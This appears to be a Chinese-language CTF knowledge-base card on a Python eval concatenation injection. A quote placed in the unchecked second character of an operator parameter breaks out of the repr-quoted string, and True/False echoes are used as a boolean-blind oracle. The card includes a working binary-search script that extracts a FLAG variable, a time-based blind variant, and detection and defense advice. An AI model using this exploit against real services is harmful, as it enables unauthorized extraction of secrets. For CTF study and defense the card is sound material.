---
id: ctf-web-python-eval-repr-concat-op-quote-breakout-blind
title: Python eval(str(repr(v1))+op+str(repr(v2))) 拼接注入：op 只校验首字符与长度 2，第二个字符填单引号破串，借 True/False 回显做布尔盲注二分读 FLAG
type: scenario
domain: ctf
path: ctf/web
technique: python-eval-repr-concat-op-quote-breakout-blind
tags:
- python
- eval
- expression-injection
- quote-breakout
- boolean-blind
- binary-search
- ctf
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1452
  verified_at: '2026-12-21T03:26:54+08:00'
  notes: 已对照原文与 4 张截图核对：op 第二字符单引号破串、repr 拼接、True/False 布尔盲注二分与原文 server.py 及脚本一致；卡内无题名/比赛名/flag 值与原题 IP（已用占位符）；与同文 f-string 卡为不同绕过原语（引号破串 vs f-string 前缀劫持），并列保留。
url: /docs/ctf/web/ctf-web-python-eval-repr-concat-op-quote-breakout-blind/
draft: false
kb_aliases:
- eval repr 拼接注入
- op 第二字符单引号破串
- repr 拼接 eval 注入
- value1 op value2 eval 表达式注入
- Python 表达式求值布尔盲注二分
---

## 一句话结论

当服务端把三个可控参数拼成 `eval(str(repr(value1)) + str(op) + str(repr(value2)))` 时：value1/value2 虽有黑名单 `( ) [ ] ' "` 且限长 64，但 op 只检查「长度 ≤2，首字符 ∈ `+-*/=!`」，第二个字符任意——提交 `op=+'` 即可让拼接结果变成 `'x'+''+<表达式>#'` 这样的合法 Python 表达式，引用 eval 命名空间里的 `FLAG`、`value1`、`source` 等全局变量构造比较表达式，再借服务端回显的 `True`/`False` 做布尔盲注，二分法逐字符读出 FLAG。

## 原理

- **拼接方式**：`calc_eval = str(repr(value1)) + str(op) + str(repr(value2))`。`repr('x')` 得 `'x'`（带引号），op 取前 2 字符，`repr(v2)` 同样带首尾单引号。
- **引号破串**：`repr('x') + "+'" + repr('+FLAG<value1+source#')` = ``'x'+''+FLAG<value1+source#'``——op 的第二字符 `'` 与前一个 `'` 合成空串，`#` 把尾部引号注释掉，得到合法表达式 `'x'+''+FLAG<value1+source`。按优先级即 `('x'+FLAG) < (value1+source)`：两边同加前缀 `'x'`，等价于 `FLAG < source`。
- **eval 命名空间里有全局变量**：`eval(calc_eval)` 在模块全局作用域求值，`FLAG`（`open('/var/www/flag').read()` 读入）以及参数变量 `value1`/`value2`/`op`/`source` 都可直接引用；`source` 的值由攻击者请求参数决定。
- **回显即 oracle**：服务端只在 `str(eval(...))` 是纯数字或 `'True'`/`'False'` 时才打印，否则打印 `Invalid`。所以把比较结果做成 True/False，就能在响应里区分。
- **二分盲注**：令 `source = 已知前缀 + chr(mid)`；表达式 `FLAG < source` 为真 ⇔ 下一字符 `< chr(mid)`；在 0x20..0x80 上二分找最小使之为真的 mid，`chr(mid-1)` 即下一位字符，逐个累加直到读完整串。
- **黑名单细节（原文）**：value1/value2 不能含 `( ) [ ] ' "`、不能为空、长度 ≤64；两者要么都是数字要么都不是（`isdigit()` 异或检查）；op 长度 ≤2、首字符白名单 `+-*/=!`——恰恰漏了第二个字符。

## 触发条件

- 服务端把用户可控参数 `repr()` 后与可选 op 拼接再 `eval`（或等价的表达式求值服务）。
- 过滤只覆盖 value 的引号/括号黑名单，op 的第二个字符未限制。
- 求值作用域里存在敏感变量（如 FLAG）或可由表达式读到的数据。
- 结果有可观测的真假差异（True/False 回显、状态码、时间等）。

## 利用步骤

1. 读源码（此类服务常带 `source=1` 参数直接回源码）确认拼接方式、黑名单与可用的全局变量名。
2. 构造破串：op=`+'`，value1=`x`，value2 以 `+` 开头并以 `#` 结尾（如 `+1<1#`），确认表达式成立、响应出现 True/False。
3. 换成目标表达式：value2=`+FLAG<value1+source#`（利用全局变量 FLAG 与 `source`），`source` 传盲注串。
4. 二分搜索：初始区间 0x20..0x80，`check(mid)` 发送 `source = flag_prefix + chr(mid)`，为真则 hi=mid，否则 lo=mid+1；结束时 `flag += chr(lo-1)`。
5. 重复直到读到结束符（如需继续可让 source 逐字节累加）。

## PoC

拼接效果（原文演示）：

```python
>>> str(repr("a")) + str("+") + str(repr("b"))
'a'+'b'
>>> str(repr("a")) + str("+'") + str(repr("< b#"))
'a'+''< b#
```

盲注脚本（思路，原文地址用占位符）：

```python
import requests, re

TARGET = 'http://target/cgi-bin/server.py'

def calc(v1, v2, op, s):
    r = requests.get(TARGET, params=dict(value1=v1, value2=v2, op=op, source=s))
    res = re.findall(r"<pre>\n>>>>([\s\S]*)\n>>> </pre>", r.content)[0].split('\n')[1]
    assert res != 'Invalid'
    return res == 'True'          # 服务端回显 True/False

def bin_search(lo, hi, check, seq=range(0x20, 0x80)):
    while lo < hi:
        mid = (lo + hi) // 2
        if check(seq[mid]): hi = mid
        else: lo = mid + 1
    return seq[lo]

flag = ''
v1, v2, op = 'x', '+FLAG<value1+source#', "+'"
while True:
    flag += chr(bin_search(0, len(range(0x20, 0x80)),
                           lambda mid: calc(v1, v2, op, flag + chr(mid))) - 1)
    print(flag)
```

## 变体与关联

- **关联（同型 eval 拼接）**：[[web-python-eval-exec-concat-expression-injection]]（可控片段拼入 eval/exec + # 截断）、[[web-python-eval-type-param-quote-break-chunked-script-rce]]（双参数引号模板拼接，type=`'` 破串）、[[ctf-web-python-eval-chr-concat-time-blind-whitelist]]（eval 白名单下 chr 拼串 + 时间盲注）。
- **关联（下一步绕过）**：[[ctf-web-python-eval-fstring-prefix-concat-injection]]——当 op 也被 get_value 黑名单过滤（引号不可用）时，改用 `op=+f` 的 f-string 注入继续做同一盲注。
- **变体**：无 True/False 回显时用 `and __import__('time').sleep(2)` 式时间盲注；op 可用 `-'`/`*'` 等同样首字符白名单 + 引号破串；value 长度受限时可缩短变量引用（如 `source`、`FLAG` 本身须是短名）。
- **边界**：value 不能含 `( ) [ ] ' "`；value 限长 64；value1/value2 类型必须一致（同为数字或同为字符串）；没有可取用的全局变量或输出不可观测时该 oracle 不成立。

## 检测与防御

- **检测**：请求参数中出现 `+'`、`#`、`FLAG`、`value1`、`source` 等可拼接进 eval 的特征；同一参数被高频替换单个字符（二分盲注的典型流量）；响应出现大量 True/False/Invalid 交替。
- **防御**：不要 `eval` 拼接字符串；必须求值时用 `ast.literal_eval` 或自建数字/运算符解析器；op 做全量白名单（如 `{'+','-','*','/','==','!=','<','>'}` 两字符整体匹配），不要只校验首字符；隐蔽敏感变量（不要放 FLAG 到 eval 全局），求值放到受限 globals（`{'__builtins__': {}}`）并显式注入白名单。
